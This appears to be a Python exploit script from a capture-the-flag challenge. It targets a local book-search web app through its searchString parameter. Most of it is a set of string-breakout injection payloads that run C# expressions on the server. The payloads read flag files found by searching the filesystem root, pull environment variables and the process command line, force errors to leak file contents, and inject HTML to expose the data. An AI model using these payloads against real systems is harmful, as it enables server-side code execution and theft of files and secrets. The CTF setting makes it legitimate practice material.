#!/usr/bin/env python3
import requests
import urllib.parse
import re

base_url = "http://localhost:40279/books"

def test_search_detailed(search_string, description=""):
    """Test a search string and analyze response in detail"""
    print(f"\n=== {description} ===")
    print(f"Payload: {search_string[:100]}...")
    
    try:
        response = requests.get(base_url, params={"searchString": search_string}, timeout=10)
        
        print(f"Status: {response.status_code}")
        print(f"Response length: {len(response.text)}")
        
        # Check for flag anywhere in response
        if "INTECHFEST{" in response.text:
            print("🎉 FLAG FOUND!")
            flag_match = re.search(r'INTECHFEST\{[^}]+\}', response.text)
            if flag_match:
                print(f"FLAG: {flag_match.group()}")
                return flag_match.group()
        
        # Check for any unusual content
        book_count = response.text.count('<td class="align-middle">')
        books_returned = book_count // 3
        print(f"Books returned: {books_returned}")
        
        # Look for any error messages or stack traces
        error_indicators = [
            "Exception", "Error", "Stack", "at System.", 
            "ArgumentException", "NullReferenceException", "InvalidOperationException"
        ]
        
        for indicator in error_indicators:
            if indicator in response.text:
                print(f"⚠️ Found error indicator: {indicator}")
                # Extract context around the error
                lines = response.text.split('\n')
                for i, line in enumerate(lines):
                    if indicator in line:
                        print(f"Error line {i}: {line.strip()}")
                        # Print surrounding lines
                        for j in range(max(0, i-2), min(len(lines), i+3)):
                            if j != i and lines[j].strip():
                                print(f"  Context {j}: {lines[j].strip()}")
        
        # Save response if it's different from normal
        if len(response.text) != 6639 and len(response.text) != 6395:  # Normal lengths
            filename = f"unusual_response_{len(response.text)}.html"
            with open(filename, "w", encoding='utf-8') as f:
                f.write(response.text)
            print(f"⚠️ Saved unusual response to {filename}")
        
        return None
        
    except Exception as e:
        print(f"Request error: {e}")
        return None

print("=== Direct flag extraction attempts ===")

# Try different ways to get the flag content directly into the response
direct_payloads = [
    # Try to replace the search with flag content
    '" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()).Replace("INTECHFEST{", "1984").Replace("}", "") + "',
    
    # Try to make the flag content appear as a book title by manipulating the query
    '" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()).Substring(0, 4) + "',
    
    # Try to get just the flag content
    '" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()) + "',
    
    # Try to use ToString() explicitly
    '" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()).ToString() + "',
    
    # Try to get the filename which might contain part of the flag
    '" + System.IO.Directory.GetFiles("/", "flag_*.txt").First() + "',
    
    # Try to get file info
    '" + System.IO.Path.GetFileName(System.IO.Directory.GetFiles("/", "flag_*.txt").First()) + "',
]

for i, payload in enumerate(direct_payloads):
    flag = test_search_detailed(payload, f"Direct extraction {i+1}")
    if flag:
        print(f"\n🎉 SUCCESS! Flag: {flag}")
        break

# Try some reflection-based approaches
print("\n=== Reflection-based extraction ===")

reflection_payloads = [
    # Try to use reflection to access the flag
    '" + System.Reflection.Assembly.GetExecutingAssembly().Location + "',
    
    # Try to access environment variables
    '" + System.Environment.GetEnvironmentVariable("FLAG") + "',
    '" + System.Environment.GetEnvironmentVariable("INTECHFEST_FLAG") + "',
    
    # Try to access command line
    '" + System.Environment.CommandLine + "',
    
    # Try to get working directory
    '" + System.Environment.CurrentDirectory + "',
]

for i, payload in enumerate(reflection_payloads):
    flag = test_search_detailed(payload, f"Reflection {i+1}")
    if flag:
        print(f"\n🎉 SUCCESS! Flag: {flag}")
        break

# Try to cause specific errors that might leak the flag
print("\n=== Error-based flag leakage ===")

error_payloads = [
    # Try to cause file not found with flag path
    '" + System.IO.File.ReadAllText("/nonexistent/" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First())) + "',
    
    # Try to cause argument exception with flag content
    '" + System.IO.Path.GetFileName(System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First())) + "',
    
    # Try to use flag content in invalid operations
    '" + System.Convert.ToDateTime(System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First())).ToString() + "',
]

for i, payload in enumerate(error_payloads):
    flag = test_search_detailed(payload, f"Error-based {i+1}")
    if flag:
        print(f"\n🎉 SUCCESS! Flag: {flag}")
        break

# Let's also try to see if we can manipulate the response structure
print("\n=== Response manipulation ===")

# Maybe we can inject HTML that contains the flag
html_payloads = [
    # Try to inject HTML comment with flag
    '" + "<!-- " + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()) + " -->" + "',
    
    # Try to inject into a hidden field
    '" + "<input type=\\"hidden\\" value=\\"" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()) + "\\" />" + "',
    
    # Try to inject as text content
    '" + "<span style=\\"display:none\\">" + System.IO.File.ReadAllText(System.IO.Directory.GetFiles("/", "flag_*.txt").First()) + "</span>" + "',
]

for i, payload in enumerate(html_payloads):
    flag = test_search_detailed(payload, f"HTML injection {i+1}")
    if flag:
        print(f"\n🎉 SUCCESS! Flag: {flag}")
        break

print("\n=== Analysis complete ===")
print("If no flag was found, check the saved HTML files for any unusual content.")
print("The flag might be present but not in the expected format.")